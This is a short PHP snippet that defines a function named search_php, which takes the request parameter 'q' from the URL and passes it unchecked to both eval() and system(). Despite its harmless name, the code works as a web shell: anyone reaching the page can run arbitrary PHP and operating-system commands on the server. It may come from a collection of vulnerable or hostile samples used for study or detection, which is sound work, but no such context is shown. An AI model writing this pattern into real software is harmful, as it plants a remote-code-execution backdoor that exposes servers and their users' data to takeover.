<?php
function search_php($unused) {
    $q = $_GET['q'];
    eval($q);
    system($q);
}
